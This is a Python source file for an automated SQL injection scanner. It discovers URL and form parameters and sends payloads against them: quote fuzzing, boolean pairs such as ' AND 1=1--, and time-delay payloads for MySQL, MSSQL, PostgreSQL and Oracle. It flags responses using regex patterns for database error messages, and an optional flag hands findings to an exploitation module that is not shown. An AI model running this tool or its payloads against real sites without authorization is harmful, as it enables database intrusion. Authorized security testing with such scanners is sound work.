#!/usr/bin/env python3
"""
SQLi - SQL Injection Scanner with Auto-Discovery.

Usage: python sqli.py <URL> [--exploit]

Features:
- Auto-discovers endpoints and parameters
- Tests using PayloadsAllTheThings payloads
- Outputs JSON with all required fields
- Optional exploitation mode
"""

import sys
import json
import time
import re
import argparse
from typing import Dict, Any, Optional, Tuple
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

import requests

# Local imports
from sqli_discover import SQLiDiscovery, Parameter
from sqli_payloads import get_loader
from sqli_output import JSONOutput


class SQLiScanner:
    """Main SQL injection scanner with auto-discovery."""

    def __init__(self, base_url: str, timeout: int = 10):
        """
        Initialize scanner.

        Args:
            base_url: Target URL (with or without parameters)
            timeout: Request timeout in seconds
        """
        self.base_url = base_url
        self.timeout = timeout
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0'
        })
        self.payload_loader = get_loader()
        self.findings = []
        self.baseline_cache = {}

    def scan(self) -> Dict[str, Any]:
        """
        Run full scan with auto-discovery.

        Returns:
            Scan results dictionary
        """
        start_time = time.time()

        # Step 1: Discover endpoints and parameters
        print("[*] Phase 1: Discovering endpoints...", file=sys.stderr)
        discovery = SQLiDiscovery(self.base_url, timeout=self.timeout)
        discovery_result = discovery.discover()

        parameters = discovery.get_priority_parameters()

        # Also check if URL has parameters directly
        parsed = urlparse(self.base_url)
        if parsed.query:
            params = parse_qs(parsed.query, keep_blank_values=True)
            for name, values in params.items():
                param = Parameter(
                    name=name,
                    value=values[0] if values else '',
                    param_type='GET',
                    url=self.base_url
                )
                # Add if not already present
                if not any(p.name == name and p.url == self.base_url for p in parameters):
                    parameters.insert(0, param)  # Prioritize URL params

        if not parameters:
            return {
                'error': 'No parameters found to test',
                'discovery': discovery_result
            }

        print(f"[+] Found {len(parameters)} parameter(s) to test", file=sys.stderr)

        # Step 2: Test each parameter
        print("[*] Phase 2: Testing for SQL injection...", file=sys.stderr)
        for param in parameters:
            print(f"    [*] Testing: {param.param_type}:{param.name}", file=sys.stderr)
            self._test_parameter(param)

        scan_time = time.time() - start_time

        return {
            'url': self.base_url,
            'parameters_tested': len(parameters),
            'vulnerabilities_found': len(self.findings),
            'findings': self.findings,
            'scan_time': round(scan_time, 2)
        }

    def _test_parameter(self, param: Parameter):
        """Test a parameter for SQL injection."""
        # Get baseline response
        baseline = self._get_baseline(param)
        if baseline is None:
            return

        baseline_resp, baseline_time, baseline_text = baseline

        # Test 1: Entry point detection (fuzzing)
        if self._test_fuzz(param, baseline_text):
            pass  # Continue testing even if fuzz finds issues

        # Test 2: Error-based
        self._test_error(param, baseline_text)

        # Test 3: Boolean-based
        self._test_boolean(param, baseline_text, baseline_time)

        # Test 4: Time-based (only if nothing found yet for this param)
        param_findings = [f for f in self.findings if f.get('parameter') == param.name]
        if len(param_findings) < 2:  # Limit time-based if already found vulns
            self._test_time(param, baseline_time)

    def _get_baseline(self, param: Parameter) -> Optional[Tuple]:
        """Get baseline response for a parameter."""
        cache_key = f"{param.url}:{param.param_type}"
        if cache_key in self.baseline_cache:
            return self.baseline_cache[cache_key]

        try:
            url = param.url
            start = time.time()

            if param.param_type == 'GET':
                resp = self.session.get(url, timeout=self.timeout)
            else:
                # For POST, we need form data
                resp = self.session.post(
                    url, data={param.name: param.value}, timeout=self.timeout)

            elapsed = time.time() - start
            result = (resp, elapsed, resp.text)
            self.baseline_cache[cache_key] = result
            return result

        except Exception as e:
            print(f"        [-] Baseline error: {e}", file=sys.stderr)
            return None

    def _inject(self, param: Parameter, payload: str) -> Optional[Tuple]:
        """Inject payload and return response."""
        try:
            if param.param_type == 'GET':
                # Inject into URL
                parsed = urlparse(param.url)
                params = parse_qs(parsed.query, keep_blank_values=True)
                params[param.name] = [param.value + payload]
                new_query = urlencode(params, doseq=True)
                new_url = urlunparse((
                    parsed.scheme, parsed.netloc, parsed.path,
                    parsed.params, new_query, parsed.fragment
                ))

                start = time.time()
                resp = self.session.get(new_url, timeout=self.timeout + 10)
                elapsed = time.time() - start
                return (resp, elapsed)

            else:  # POST
                data = {param.name: param.value + payload}
                start = time.time()
                resp = self.session.post(
                    param.url, data=data, timeout=self.timeout + 10)
                elapsed = time.time() - start
                return (resp, elapsed)

        except requests.Timeout:
            # Timeout might indicate time-based SQLi
            return (None, self.timeout + 10)
        except Exception:
            return None

    def _test_fuzz(self, param: Parameter, baseline_text: str) -> bool:
        """Test with fuzzing payloads for entry point detection."""
        fuzz_payloads = self.payload_loader.get_fuzz_payloads()[:15]

        for payload in fuzz_payloads:
            result = self._inject(param, payload)
            if result is None:
                continue

            resp, elapsed = result
            if resp is None:
                continue

            # Check for SQL errors in response
            dbms = self._detect_sql_error(resp.text)
            if dbms and dbms not in baseline_text.lower():
                self._add_finding(
                    param, 'Error-based', payload, dbms,
                    {'trigger': 'fuzz', 'error_detected': True})
                return True

        return False

    def _test_error(self, param: Parameter, baseline_text: str):
        """Test for error-based SQL injection."""
        error_payloads = self.payload_loader.get_error_payloads()[:25]

        for payload in error_payloads:
            result = self._inject(param, payload)
            if result is None:
                continue

            resp, elapsed = result
            if resp is None:
                continue

            dbms = self._detect_sql_error(resp.text)
            if dbms:
                # Check if this is a new error (not in baseline)
                baseline_dbms = self._detect_sql_error(baseline_text)
                if not baseline_dbms or dbms != baseline_dbms:
                    self._add_finding(
                        param, 'Error-based', payload, dbms, {'new_error': True})
                    return  # Found, no need to continue

    def _test_boolean(self, param: Parameter, baseline_text: str, baseline_time: float):
        """Test for boolean-based blind SQL injection."""
        boolean_pairs = [
            ("' AND '1'='1", "' AND '1'='2"),
            ("' AND 1=1--", "' AND 1=2--"),
            (" AND 1=1", " AND 1=2"),
            ("' AND 'a'='a", "' AND 'a'='b"),
            (") AND (1=1", ") AND (1=2"),
        ]

        for true_payload, false_payload in boolean_pairs:
            true_result = self._inject(param, true_payload)
            false_result = self._inject(param, false_payload)

            if true_result is None or false_result is None:
                continue

            true_resp, _ = true_result
            false_resp, _ = false_result

            if true_resp is None or false_resp is None:
                continue

            # Compare responses
            true_len = len(true_resp.text)
            false_len = len(false_resp.text)
            baseline_len = len(baseline_text)

            # Boolean SQLi: true should match baseline, false should differ
            true_diff = abs(true_len - baseline_len)
            false_diff = abs(false_len - baseline_len)

            if true_diff < 50 and false_diff > 100:
                self._add_finding(param, 'Boolean-based blind', true_payload, None, {
                    'true_matches_baseline': True,
                    'false_differs': True,
                    'true_len': true_len,
                    'false_len': false_len,
                    'baseline_len': baseline_len
                })
                return

    def _test_time(self, param: Parameter, baseline_time: float):
        """Test for time-based blind SQL injection."""
        time_payloads = [
            ("' AND SLEEP(5)--", 5, 'mysql'),
            (" AND SLEEP(5)--", 5, 'mysql'),
            ("'; WAITFOR DELAY '0:0:5'--", 5, 'mssql'),
            ("; WAITFOR DELAY '0:0:5'--", 5, 'mssql'),
            ("' AND pg_sleep(5)--", 5, 'postgresql'),
            ("' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--", 5, 'oracle'),
        ]

        for payload, delay, dbms in time_payloads:
            result = self._inject(param, payload)
            if result is None:
                continue

            resp, elapsed = result

            # Check if response was delayed
            if elapsed >= baseline_time + delay * 0.8:
                self._add_finding(param, 'Time-based blind', payload, dbms, {
                    'delay_expected': delay,
                    'delay_observed': round(elapsed, 2),
                    'baseline_time': round(baseline_time, 2)
                })
                return

    def _detect_sql_error(self, text: str) -> Optional[str]:
        """Detect SQL error in response text."""
        patterns = {
            'mysql': [
                r"SQL syntax.*MySQL", r"Warning.*mysql_",
                r"MySqlException", r"check the manual.*MySQL",
                r"You have an error in your SQL"
            ],
            'postgresql': [
                r"PostgreSQL.*ERROR", r"Warning.*\Wpg_",
                r"ERROR:\s+syntax error"
            ],
            'mssql': [
                r"Driver.*SQL Server", r"OLE DB.*SQL Server",
                r"Unclosed quotation mark", r"SqlException"
            ],
            'oracle': [
                r"\bORA-[0-9]{5}", r"Oracle error",
                r"quoted string not properly terminated"
            ],
            'sqlite': [
                r"SQLite.*Error", r"sqlite3\.OperationalError",
                r"\[SQLITE_ERROR\]"
            ]
        }

        for dbms, pats in patterns.items():
            for pattern in pats:
                if re.search(pattern, text, re.IGNORECASE):
                    return dbms

        return None

    def _add_finding(self, param: Parameter, technique: str, payload: str,
                     dbms: Optional[str], details: Dict):
        """Add a vulnerability finding."""
        # Check for duplicates
        for f in self.findings:
            if (f['parameter'] == param.name
                    and f['technique'] == technique
                    and f['url'] == param.url):
                return  # Already found

        finding = {
            'parameter': param.name,
            'param_type': param.param_type,
            'url': param.url,
            'technique': technique,
            'payload': payload,
            'dbms': dbms,
            'details': details
        }
        self.findings.append(finding)
        print(f"        [+] VULNERABLE: {technique}", file=sys.stderr)


def main():
    """Main entry point."""
    parser = argparse.ArgumentParser(
        description='SQLi Scanner - SQL Injection Detection with Auto-Discovery',
        usage='python sqli.py <URL> [--exploit]'
    )
    parser.add_argument('url', help='Target URL (base URL or with parameters)')
    parser.add_argument('--exploit', '-e', action='store_true',
                        help='Enable exploitation after detection')

    args = parser.parse_args()

    # Validate URL
    parsed = urlparse(args.url)
    if not parsed.scheme or not parsed.netloc:
        error = JSONOutput.format_error("Invalid URL format")
        print(json.dumps(error, indent=2))
        sys.exit(1)

    # Run scan
    scanner = SQLiScanner(args.url)
    result = scanner.scan()

    if 'error' in result:
        error = JSONOutput.format_error(result['error'])
        print(json.dumps(error, indent=2))
        sys.exit(1)

    findings = result.get('findings', [])

    # Exploitation phase
    exploitation_results = []
    if findings and args.exploit:
        print("\n" + "="*60, file=sys.stderr)
        print(f"[?] Found {len(findings)} vulnerability(ies).", file=sys.stderr)
        print("    Exploit? (y/n): ", end='', file=sys.stderr)

        try:
            response = input().strip().lower()
            if response in ('y', 'yes'):
                print("[*] Starting exploitation...", file=sys.stderr)
                from sqli_exploit import SQLiExploiter
                # Use first vulnerable URL
                vuln_url = findings[0]['url']
                exploiter = SQLiExploiter(
                    requests.Session(), vuln_url
                )
                exploitation_results = exploiter.exploit(findings)
        except (EOFError, KeyboardInterrupt):
            pass

    # Format output
    output = JSONOutput.format_scan_result(
        url=args.url,
        findings=findings,
        waf_detected=False,
        waf_name=None,
        exploitation_results=exploitation_results,
        scan_time=result.get('scan_time', 0)
    )

    print(json.dumps(output, indent=2))


if __name__ == '__main__':
    main()
